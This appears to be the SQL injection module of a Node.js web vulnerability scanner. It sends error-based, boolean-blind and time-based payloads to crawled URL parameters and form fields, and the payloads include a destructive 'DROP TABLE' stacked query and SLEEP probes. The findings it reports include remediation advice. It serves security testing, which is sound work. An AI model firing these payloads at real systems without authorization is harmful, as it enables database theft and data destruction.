/**
 * Active SQL Injection Tester — Tests URL parameters and form inputs
 * for error-based, boolean-based blind, and time-based blind SQL injection.
 */

const axios = require('axios');
const https = require('https');
const { URL } = require('url');

class SQLiTester {
  constructor(options = {}) {
    this.timeout = options.timeout || 15000;
    this.userAgent = options.userAgent || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
    this.maxTests = options.maxTests || 300;
    this.testCount = 0;
    this.timingThreshold = 4000; // 4 seconds for time-based blind

    // SQL Injection payloads organized by technique
    this.payloads = {
      // Error-based: trigger SQL syntax errors to confirm injection
      errorBased: [
        { payload: "'", desc: 'Single quote' },
        { payload: '"', desc: 'Double quote' },
        { payload: "' OR '1'='1", desc: 'Classic OR bypass' },
        { payload: "' OR '1'='1' --", desc: 'OR bypass with comment' },
        { payload: "' OR '1'='1' /*", desc: 'OR bypass with block comment' },
        { payload: "1' ORDER BY 100--", desc: 'ORDER BY column enumeration' },
        { payload: "1 UNION SELECT NULL--", desc: 'UNION SELECT probe' },
        { payload: "1' UNION SELECT NULL,NULL--", desc: 'UNION SELECT 2 columns' },
        { payload: "1' UNION SELECT NULL,NULL,NULL--", desc: 'UNION SELECT 3 columns' },
        { payload: "' HAVING 1=1--", desc: 'HAVING clause injection' },
        { payload: "' GROUP BY 1--", desc: 'GROUP BY injection' },
        { payload: "1; DROP TABLE test--", desc: 'Stacked query probe (dangerous - detection only)' },
      ],

      // Boolean-based blind: detect differences between true/false conditions
      booleanBlind: [
        { truePayload: "' OR 1=1--", falsePayload: "' OR 1=2--", desc: 'Boolean OR condition' },
        { truePayload: "' AND 1=1--", falsePayload: "' AND 1=2--", desc: 'Boolean AND condition' },
        { truePayload: "1' AND '1'='1", falsePayload: "1' AND '1'='2", desc: 'String comparison' },
        { truePayload: "1 AND 1=1", falsePayload: "1 AND 1=2", desc: 'Numeric boolean' },
      ],

      // Time-based blind: use SLEEP/WAITFOR to detect injection via response timing
      timeBased: [
        { payload: "' OR SLEEP(5)--", desc: 'MySQL SLEEP', db: 'MySQL' },
        { payload: "1' AND SLEEP(5)--", desc: 'MySQL SLEEP AND', db: 'MySQL' },
        { payload: "'; WAITFOR DELAY '0:0:5'--", desc: 'MSSQL WAITFOR', db: 'MSSQL' },
        { payload: "' OR pg_sleep(5)--", desc: 'PostgreSQL pg_sleep', db: 'PostgreSQL' },
        { payload: "1; SELECT SLEEP(5);", desc: 'Stacked MySQL SLEEP', db: 'MySQL' },
      ]
    };

    // SQL error signatures across databases
    this.errorSignatures = [
      // MySQL
      { pattern: /you have an error in your sql syntax/i, db: 'MySQL' },
      { pattern: /warning.*mysql/i, db: 'MySQL' },
      { pattern: /unclosed quotation mark/i, db: 'MySQL/MSSQL' },
      { pattern: /mysql_fetch/i, db: 'MySQL' },
      { pattern: /mysqli/i, db: 'MySQL' },

      // PostgreSQL
      { pattern: /pg_query/i, db: 'PostgreSQL' },
      { pattern: /pg_exec/i, db: 'PostgreSQL' },
      { pattern: /postgresql.*error/i, db: 'PostgreSQL' },
      { pattern: /unterminated quoted string/i, db: 'PostgreSQL' },

      // MSSQL
      { pattern: /microsoft.*odbc/i, db: 'MSSQL' },
      { pattern: /microsoft.*sql.*server/i, db: 'MSSQL' },
      { pattern: /sql server.*error/i, db: 'MSSQL' },
      { pattern: /\[sqlstate\]/i, db: 'MSSQL' },

      // SQLite
      { pattern: /sqlite.*error/i, db: 'SQLite' },
      { pattern: /sqlite3\./i, db: 'SQLite' },
      { pattern: /near.*syntax error/i, db: 'SQLite' },

      // Oracle
      { pattern: /ora-\d{5}/i, db: 'Oracle' },
      { pattern: /oracle.*error/i, db: 'Oracle' },

      // Generic
      { pattern: /sql syntax.*error/i, db: 'Unknown' },
      { pattern: /syntax error.*sql/i, db: 'Unknown' },
      { pattern: /unexpected end of sql/i, db: 'Unknown' },
      { pattern: /quoted string not properly terminated/i, db: 'Unknown' },
      { pattern: /sql command not properly ended/i, db: 'Unknown' },
    ];

    this.axiosInstance = axios.create({
      timeout: this.timeout,
      maxRedirects: 3,
      validateStatus: () => true,
      headers: { 'User-Agent': this.userAgent },
      httpsAgent: new https.Agent({ rejectUnauthorized: false })
    });
  }

  /**
   * Test for SQL injection vulnerabilities
   */
  async test(crawlResults, onProgress) {
    const findings = [];
    this.testCount = 0;

    // Test URL parameters
    if (onProgress) onProgress('Testing URL parameters for SQL injection...');
    const paramFindings = await this._testUrlParams(crawlResults, onProgress);
    findings.push(...paramFindings);

    // Test form inputs
    if (onProgress) onProgress('Testing form inputs for SQL injection...');
    const formFindings = await this._testForms(crawlResults, onProgress);
    findings.push(...formFindings);

    if (onProgress) onProgress(`SQLi testing complete: ${findings.length} potential SQLi found (${this.testCount} tests)`);

    return findings;
  }

  /** Test URL parameters for SQL injection */
  async _testUrlParams(crawlResults, onProgress) {
    const findings = [];
    const pages = crawlResults.pages || [];

    // Gather pages with params
    const testTargets = [];
    for (const page of pages.slice(0, 15)) {
      try {
        const parsed = new URL(page.url);
        for (const [param] of parsed.searchParams) {
          testTargets.push({ baseUrl: page.url, param });
        }
      } catch (e) {}
    }

    // Also test discovered parameters on dynamic-looking pages
    for (const page of pages.filter(p => /\?|\.php|\.asp|\.jsp|id=|page=|search=/i.test(p.url)).slice(0, 10)) {
      for (const param of (crawlResults.parameters || []).slice(0, 10)) {
        testTargets.push({ baseUrl: page.url, param });
      }
    }

    for (const { baseUrl, param } of testTargets.slice(0, 25)) {
      if (this.testCount >= this.maxTests) break;

      // Get baseline response first
      let baselineResponse;
      try {
        baselineResponse = await this.axiosInstance.get(baseUrl);
      } catch (e) { continue; }
      const baselineBody = typeof baselineResponse.data === 'string' ? baselineResponse.data : '';

      // 1. Error-based testing
      for (const sqli of this.payloads.errorBased.slice(0, 5)) {
        if (this.testCount >= this.maxTests) break;
        this.testCount++;

        try {
          const testUrl = new URL(baseUrl);
          testUrl.searchParams.set(param, sqli.payload);
          const response = await this.axiosInstance.get(testUrl.toString());
          const body = typeof response.data === 'string' ? response.data : '';

          const errorMatch = this._detectSQLError(body);
          if (errorMatch && !this._detectSQLError(baselineBody)) {
            findings.push(this._createFinding(
              'error-based', param, sqli, testUrl.toString(), errorMatch, 'GET'
            ));
            break; // Found SQLi for this param, move on
          }
        } catch (e) {}
      }

      // 2. Boolean-based blind testing
      for (const sqli of this.payloads.booleanBlind.slice(0, 3)) {
        if (this.testCount >= this.maxTests) break;
        this.testCount += 2;

        try {
          const trueUrl = new URL(baseUrl);
          trueUrl.searchParams.set(param, sqli.truePayload);
          const trueResp = await this.axiosInstance.get(trueUrl.toString());
          const trueBody = typeof trueResp.data === 'string' ? trueResp.data : '';

          const falseUrl = new URL(baseUrl);
          falseUrl.searchParams.set(param, sqli.falsePayload);
          const falseResp = await this.axiosInstance.get(falseUrl.toString());
          const falseBody = typeof falseResp.data === 'string' ? falseResp.data : '';

          // If true condition gives different response than false condition, and true condition
          // is similar to baseline, it's likely a boolean-based blind SQLi
          const trueSimilarity = this._similarity(baselineBody, trueBody);
          const falseSimilarity = this._similarity(baselineBody, falseBody);

          if (trueSimilarity > 0.8 && falseSimilarity < 0.6 && trueBody.length !== falseBody.length) {
            findings.push({
              title: `Boolean-Based Blind SQL Injection in "${param}" Parameter`,
              severity: 'critical',
              category: 'SQL Injection',
              cwe: 'CWE-89',
              type: 'sqli_blind_boolean',
              location: baseUrl,
              description: `Boolean-based blind SQL injection detected in the "${param}" parameter. The application responds differently to TRUE (${sqli.truePayload}) vs FALSE (${sqli.falsePayload}) SQL conditions, indicating the input is interpreted as SQL.\n\nTrue response length: ${trueBody.length}, False response length: ${falseBody.length}`,
              impact: 'An attacker can extract the entire database contents one bit at a time using boolean conditions. This includes usernames, passwords, personal data, and potentially admin credentials.',
              proof_of_concept: `TRUE condition: GET ${trueUrl.toString()} → ${trueResp.status} (${trueBody.length} bytes)\nFALSE condition: GET ${falseUrl.toString()} → ${falseResp.status} (${falseBody.length} bytes)\n\nThe server returns different content based on whether the SQL condition is true or false.`,
              remediation: 'Use parameterized queries (prepared statements) for ALL database operations. Never concatenate user input into SQL queries.',
              confidence: 'medium',
              detected_by: ['sqli-tester']
            });
            break;
          }
        } catch (e) {}
      }

      // 3. Time-based blind testing (only if no findings yet for this param)
      const hasParamFinding = findings.some(f => f.location?.includes(param));
      if (!hasParamFinding && this.testCount < this.maxTests) {
        for (const sqli of this.payloads.timeBased.slice(0, 2)) {
          if (this.testCount >= this.maxTests) break;
          this.testCount++;

          try {
            const testUrl = new URL(baseUrl);
            testUrl.searchParams.set(param, sqli.payload);
            const start = Date.now();
            await this.axiosInstance.get(testUrl.toString(), { timeout: 20000 });
            const elapsed = Date.now() - start;

            if (elapsed >= this.timingThreshold) {
              findings.push({
                title: `Time-Based Blind SQL Injection in "${param}" (${sqli.db})`,
                severity: 'critical',
                category: 'SQL Injection',
                cwe: 'CWE-89',
                type: 'sqli_blind_time',
                location: testUrl.toString(),
                description: `Time-based blind SQL injection detected. The server delayed ${elapsed}ms when a ${sqli.db} SLEEP/delay payload was injected into the "${param}" parameter (threshold: ${this.timingThreshold}ms). ${sqli.desc}.`,
                impact: 'An attacker can extract database contents using time-based techniques, though slower than boolean-based. The entire database can still be compromised.',
                proof_of_concept: `GET ${testUrl.toString()}\n\nResponse time: ${elapsed}ms (normal: <${this.timingThreshold}ms)\nThis confirms the SQL payload "${sqli.payload}" was executed by the ${sqli.db} database.`,
                remediation: 'Use parameterized queries. Never concatenate user input into SQL statements. Use an ORM like Sequelize, Prisma, or SQLAlchemy.',
                confidence: 'high',
                detected_by: ['sqli-tester']
              });
              break;
            }
          } catch (e) {}
        }
      }
    }

    return findings;
  }

  /** Test form inputs for SQL injection */
  async _testForms(crawlResults, onProgress) {
    const findings = [];
    const forms = crawlResults.forms || [];

    for (const form of forms.slice(0, 10)) {
      if (this.testCount >= this.maxTests) break;

      for (const input of form.inputs) {
        if (this.testCount >= this.maxTests) break;
        if (['hidden', 'submit', 'button', 'file', 'image'].includes(input.type)) continue;

        for (const sqli of this.payloads.errorBased.slice(0, 4)) {
          if (this.testCount >= this.maxTests) break;
          this.testCount++;

          try {
            const formData = {};
            for (const field of form.inputs) {
              formData[field.name] = field.name === input.name ? sqli.payload : (field.value || 'test');
            }

            let response;
            if (form.method === 'POST') {
              response = await this.axiosInstance.post(form.action, new URLSearchParams(formData).toString(), {
                headers: { 'Content-Type': 'application/x-www-form-urlencoded' }
              });
            } else {
              const testUrl = new URL(form.action);
              Object.entries(formData).forEach(([k, v]) => testUrl.searchParams.set(k, v));
              response = await this.axiosInstance.get(testUrl.toString());
            }

            const body = typeof response.data === 'string' ? response.data : '';
            const errorMatch = this._detectSQLError(body);

            if (errorMatch) {
              findings.push({
                title: `SQL Injection via Form Field "${input.name}" (${form.method})`,
                severity: 'critical',
                category: 'SQL Injection',
                cwe: 'CWE-89',
                type: 'sqli_error',
                location: `Form: ${form.action} | Field: ${input.name}`,
                description: `Error-based SQL injection detected. Injecting "${sqli.payload}" into the "${input.name}" form field triggers a ${errorMatch.db} SQL error: "${errorMatch.matched}". This confirms unsanitized user input reaches the SQL query.`,
                impact: 'An attacker can read, modify, or delete database data. In severe cases, this can lead to complete server compromise through OS command execution.',
                proof_of_concept: `${form.method} ${form.action}\n${Object.entries(formData).map(([k, v]) => `${k}=${encodeURIComponent(v)}`).join('&')}\n\nSQL Error in response: "${errorMatch.matched}"`,
                remediation: 'Use parameterized queries for all database operations. Implement input validation and WAF rules.',
                confidence: 'high',
                detected_by: ['sqli-tester']
              });
              break;
            }
          } catch (e) {}
        }
      }
    }

    return findings;
  }

  /** Detect SQL error messages in response */
  _detectSQLError(body) {
    for (const sig of this.errorSignatures) {
      const match = body.match(sig.pattern);
      if (match) {
        return { db: sig.db, matched: match[0] };
      }
    }
    return null;
  }

  /** Create an error-based SQLi finding */
  _createFinding(type, param, sqli, url, errorMatch, method) {
    return {
      title: `Error-Based SQL Injection in "${param}" Parameter (${errorMatch.db})`,
      severity: 'critical',
      category: 'SQL Injection',
      cwe: 'CWE-89',
      type: 'sqli_error',
      location: url,
      description: `Error-based SQL injection confirmed. Payload "${sqli.payload}" (${sqli.desc}) injected into the "${param}" parameter triggers a ${errorMatch.db} database error: "${errorMatch.matched}". This proves user input is directly concatenated into SQL queries.`,
      impact: 'Full database compromise. An attacker can read all data, modify records, delete tables, and potentially execute operating system commands.',
      proof_of_concept: `${method} ${url}\n\nSQL Error detected: "${errorMatch.matched}"\nPayload used: ${sqli.payload}\nDatabase: ${errorMatch.db}`,
      remediation: 'Use parameterized queries (prepared statements). Never concatenate user input into SQL. Use an ORM.',
      confidence: 'high',
      detected_by: ['sqli-tester']
    };
  }

  /** Calculate rough text similarity */
  _similarity(a, b) {
    if (!a || !b) return 0;
    if (a === b) return 1;
    const lenA = a.length, lenB = b.length;
    if (lenA === 0 || lenB === 0) return 0;
    // Use length ratio as a quick similarity metric
    const ratio = Math.min(lenA, lenB) / Math.max(lenA, lenB);
    // Also check if content overlaps
    const sampleA = a.substring(0, 500);
    const sampleB = b.substring(0, 500);
    let matches = 0;
    const wordsA = sampleA.split(/\s+/);
    const wordsB = new Set(sampleB.split(/\s+/));
    for (const w of wordsA) { if (wordsB.has(w)) matches++; }
    const wordOverlap = wordsA.length > 0 ? matches / wordsA.length : 0;
    return (ratio + wordOverlap) / 2;
  }
}

module.exports = SQLiTester;
